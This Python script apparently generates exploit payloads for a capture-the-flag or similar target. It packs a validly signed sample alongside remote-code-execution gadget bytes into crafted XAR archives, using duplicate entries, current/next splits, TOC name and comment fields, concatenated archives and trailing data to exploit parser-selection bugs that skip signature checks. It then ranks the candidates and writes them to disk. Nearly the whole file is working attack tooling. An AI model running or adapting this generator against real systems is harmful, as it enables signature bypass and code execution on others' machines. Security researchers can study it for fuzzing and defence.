#!/usr/bin/env python3
"""Build a compact queue for XAR archive parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import html
import importlib.util
import json
import re
import struct
import sys
import time
import zlib
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-xar-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown XAR value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def xtext(data: bytes) -> str:
    text = data.replace(b"\x00", b"\n").decode("latin1", "replace")
    return html.escape(text, quote=False)


def xar_blob(files: list[tuple[str, bytes, str]], trailing: bytes = b"") -> bytes:
    heap = bytearray()
    file_nodes = []
    for idx, (name, data, comment) in enumerate(files, 1):
        offset = len(heap)
        heap.extend(data)
        file_nodes.append(
            f"<file id=\"{idx}\"><name>{html.escape(name)}</name><type>file</type><comment>{xtext(comment.encode('latin1', 'replace'))}</comment>"
            f"<data><offset>{offset}</offset><size>{len(data)}</size><length>{len(data)}</length><encoding style=\"application/octet-stream\"/></data></file>"
        )
    toc = ("<?xml version=\"1.0\"?><xar><toc>" + "".join(file_nodes) + "</toc></xar>").encode("utf-8")
    toc_z = zlib.compress(toc)
    header = struct.pack(">IHHQQI", 0x78617221, 28, 1, len(toc_z), len(toc), 0)
    return header + toc_z + bytes(heap) + trailing


def make_xar(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    texts = [fields_text(group, value_mode) for group in groups]
    if container_kind == "heap_files":
        return xar_blob([(f"save{idx}.bak", text, f"save{idx}") for idx, text in enumerate(texts)])
    if container_kind == "duplicate_heap_files":
        return xar_blob([("save.bak", text, "duplicate save") for text in texts])
    if container_kind == "current_next_heap_files":
        names = ["current/save.bak", "next/save.bak", "active.txt"]
        return xar_blob([(names[idx % len(names)], text, names[idx % len(names)]) for idx, text in enumerate(texts)])
    if container_kind == "toc_name_values":
        return xar_blob([(xtext(text)[:220] or f"save{idx}", b"", f"name{idx}") for idx, text in enumerate(texts)])
    if container_kind == "toc_comment_values":
        return xar_blob([(f"save{idx}.bak", b"", xtext(text)[:500]) for idx, text in enumerate(texts)])
    if container_kind == "toc_and_heap_split":
        first = texts[:1] or [b""]
        rest = texts[1:] or texts[:1]
        files = [("toc-" + xtext(first[0])[:180], b"", "toc first")]
        files.extend((f"save{idx}.bak", text, f"heap{idx}") for idx, text in enumerate(rest))
        return xar_blob(files)
    if container_kind == "concatenated_xars":
        first = xar_blob([("save.bak", texts[0] if texts else b"", "first")])
        rest = xar_blob([(f"save{idx}.bak", text, "rest") for idx, text in enumerate(texts[1:] or texts[:1])])
        return first + rest
    if container_kind == "trailing_blob":
        first = texts[:1] or [b""]
        rest = b"\n".join(texts[1:] or texts[:1])
        return xar_blob([("save.bak", first[0], "first")], trailing=rest)
    raise ValueError(f"unknown XAR container kind {container_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"duplicate_heap_files", "current_next_heap_files", "toc_and_heap_split", "toc_comment_values"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 1400
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_xar(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = [
        "heap_files",
        "duplicate_heap_files",
        "current_next_heap_files",
        "toc_name_values",
        "toc_comment_values",
        "toc_and_heap_split",
        "concatenated_xars",
        "trailing_blob",
    ]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "xar_valid_then_rce_entries", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "xar_rce_then_valid_entries", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "xar_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "xar_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest)], [("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "xar_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest)], [(payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "xar_full_inner_valid_then_rce_entries", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "xar_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "xar_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner)], [("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "xar_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner)], [("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_xar_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_xar",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in XAR zlib-compressed XML TOCs and heap file data to target XAR parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_xar_rank"] = idx
        rec["inner_xar_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
